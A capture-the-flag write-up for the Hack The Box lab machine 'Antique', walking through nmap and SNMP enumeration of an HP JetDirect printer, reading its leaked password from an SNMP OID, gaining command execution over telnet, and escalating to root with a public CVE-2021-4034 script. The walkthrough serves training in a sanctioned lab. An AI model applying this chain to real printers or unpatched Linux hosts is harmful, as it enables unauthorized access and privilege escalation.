---
layout: post
title: "Antique"
date: 2023-12-26T18:58:00
categories: [easy]
os: "linux"
tags: [polkit]
draft: false
owner: "rev_figueron"
permissions: "-rwxr-xr-x"
filesize: "24KB"
icon: "terminal"
type: "file"
---

<p>
    <a href="https://app.hackthebox.com/machines/400">
        <img src="https://labs.hackthebox.com/storage/avatars/b966fca9d30da209a90dffad5f390acf.png" width="500"
        alt="Descripción">
    </a>
</p>

# Antique Writeup

## Table of Contents

1. [Service Enumeration](#1-recon)
2. [SNMP Enum](#2-snmp-enum)
3. [Privilege Escalation](#3-privilege-escalation)

## 1. Recon

As usual, we start with an Nmap scan to identify open ports and services.

```bash
figueron@kali$ nmap -p- --min-rate 10000 -oA scans/nmap-alltcp 10.10.11.107
Starting Nmap 7.80 ( https://nmap.org ) at 2022-05-02 00:47 UTC
Nmap scan report for 10.10.11.107
Host is up (0.097s latency).
Not shown: 65534 closed ports
PORT   STATE SERVICE
23/tcp open  telnet

Nmap done: 1 IP address (1 host up) scanned in 8.00 seconds
figueron@kali$ nmap -p 23 -sCV -oA scans/nmap-tcpscripts 10.10.11.107
Starting Nmap 7.80 ( https://nmap.org ) at 2022-05-02 00:50 UTC
Nmap scan report for 10.10.11.107
Host is up (0.090s latency).

PORT   STATE SERVICE VERSION
23/tcp open  telnet?
| fingerprint-strings: 
|   DNSStatusRequestTCP, DNSVersionBindReqTCP, FourOhFourRequest, GenericLines, GetRequest, HTTPOptions, Help, JavaRMI, Kerberos, LANDesk-RC, LDAPBindReq, LDAPSearchReq, LPDString, NCP, NotesRPC, RPCCheck, RTSPRequest, SIPOptions, SMBProgNeg, SSLSessionReq, TLSSessionReq, TerminalServer, TerminalServerCookie, WMSRequest, X11Probe, afp, giop, ms-sql-s, oracle-tns, tn3270: 
|     JetDirect
|     Password:
|   NULL: 
|_    JetDirect
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port23-TCP:V=7.80%I=7%D=5/2%Time=626F2AC3%P=x86_64-pc-linux-gnu%r(NULL,
SF:F,"\nHP\x20JetDirect\n\n")%r(GenericLines,19,"\nHP\x20JetDirect\n\nPass
...[snip]...
SF:rect\n\nPassword:\x20");

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 166.19 seconds
```

As we only have port 23 open, we can try to connect to it using `telnet`.

```bash 
figueron@kali$ telnet 10.10.11.107
Trying 10.10.11.107...
Connected to 10.10.11.107.
Escape character is '^]'.

HP JetDirect

Password:
```

We try to log with some common credentials, but they dont work, so lets try to search for udp ports.

```bash
figueron@kali$ sudo nmap -sU --top-ports 10 -sV 10.10.11.107
Starting Nmap 7.80 ( https://nmap.org ) at 2022-05-02 10:22 UTC
Nmap scan report for 10.10.11.107
Host is up (0.090s latency).

PORT     STATE  SERVICE      VERSION
53/udp   closed domain
67/udp   closed dhcps
123/udp  closed ntp
135/udp  closed msrpc
137/udp  closed netbios-ns
138/udp  closed netbios-dgm
161/udp  open   snmp         SNMPv1 server (public)
445/udp  closed microsoft-ds
631/udp  closed ipp
1434/udp closed ms-sql-m

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 12.35 seconds
```

We can see that we have an SNMP service running on port 161, so we can try to enumerate it.

## 2. SNMP Enum

```bash 
figueron@kali$ snmpwalk -v 2c -c public 10.10.11.107
iso.3.6.1.2.1 = STRING: "HTB Printer"
```

This is a printer, there are lots of blogs about printers and how to exploit them, so we can try to search for some exploits. [Hacking Network Printers](https://www.irongeek.com/i.php?page=security/networkprinterhacking)

```bash
figueron@kali$ snmpwalk -v 2c -c public 10.10.11.107 .1.3.6.1.4.1.11.2.3.9.1.1.13.0
iso.3.6.1.4.1.11.2.3.9.1.1.13.0 = BITS: 50 40 73 73 77 30 72 64 40 31 32 33 21 21 31 32 
33 1 3 9 17 18 19 22 23 25 26 27 30 31 33 34 35 37 38 39 42 43 49 50 51 54 57 58 61 65 74 75 79 82 83 86 90 91 94 95 98 103 106 111 114 115 119 122 123 126 130 131 134 135 
```

Now, just convert the hex to ascii and use this password to login to the telnet service.

```bash
figueron@kali$ telnet 10.10.11.107
Trying 10.10.11.107...
Connected to 10.10.11.107.
Escape character is '^]'.

HP JetDirect

Password: xxxxxxxx
```

Inside the printer shell, we can use exec to run commands in the same way as a bash shell.

```bash
> exec id
uid=7(lp) gid=7(lp) groups=7(lp),19(lpadmin)
```

So we just set up a reverse shell to get the user flag.

We are logged in as **lp**, which can read the flag.

## 3. Privilege Escalation

If we run Linpeas, we can see that this kernel version is vunerable to polkit exploit.

```bash
lp@antique:/dev/shm$ dpkg -s policykit-1
Package: policykit-1
Status: install ok installed
Priority: optional
Section: admin
Installed-Size: 560
Maintainer: Ubuntu Developers <ubuntu-devel-discuss@lists.ubuntu.com>
Architecture: amd64
Multi-Arch: foreign
Version: 0.105-26ubuntu1.1
Depends: dbus, libpam-systemd, libc6 (>= 2.7), libexpat1 (>= 2.0.1), libglib2.0-0 (>= 2.37.3), libpam0g (>= 0.99.7.1), libpolkit-agent-1-0 (= 0.105-26ubuntu1.1), libpolkit-gobject-1-0 (= 0.105-26ubuntu1.1), libsystemd0 (>= 213)
Conffiles:
 /etc/pam.d/polkit-1 7c794427f656539b0d4659b030904fe0
 /etc/polkit-1/localauthority.conf.d/50-localauthority.conf 2adb9d174807b0a3521fabf03792fbc8
 /etc/polkit-1/localauthority.conf.d/51-ubuntu-admin.conf c4dbd2117c52f367f1e8b8c229686b10
Description: framework for managing administrative policies and privileges
 PolicyKit is an application-level toolkit for defining and handling the policy
 that allows unprivileged processes to speak to privileged processes.
 .
 It is a framework for centralizing the decision making process with respect to
 granting access to privileged operations for unprivileged (desktop)
 applications.
Homepage: https://www.freedesktop.org/wiki/Software/polkit/
Original-Maintainer: Utopia Maintenance Team <pkg-utopia-maintainers@lists.alioth.debian.org>
```

This can be exploited with [CVE-2021-4034](https://github.com/joeammond/CVE-2021-4034), so we can use this exploit to get root.

```bash
lp@antique:/dev/shm$ python3 CVE-2021-4034.py
[+] Creating shared library for exploit code.
[+] Calling execve()
# id
uid=0(root) gid=7(lp) groups=7(lp),19(lpadmin)
```

Done!!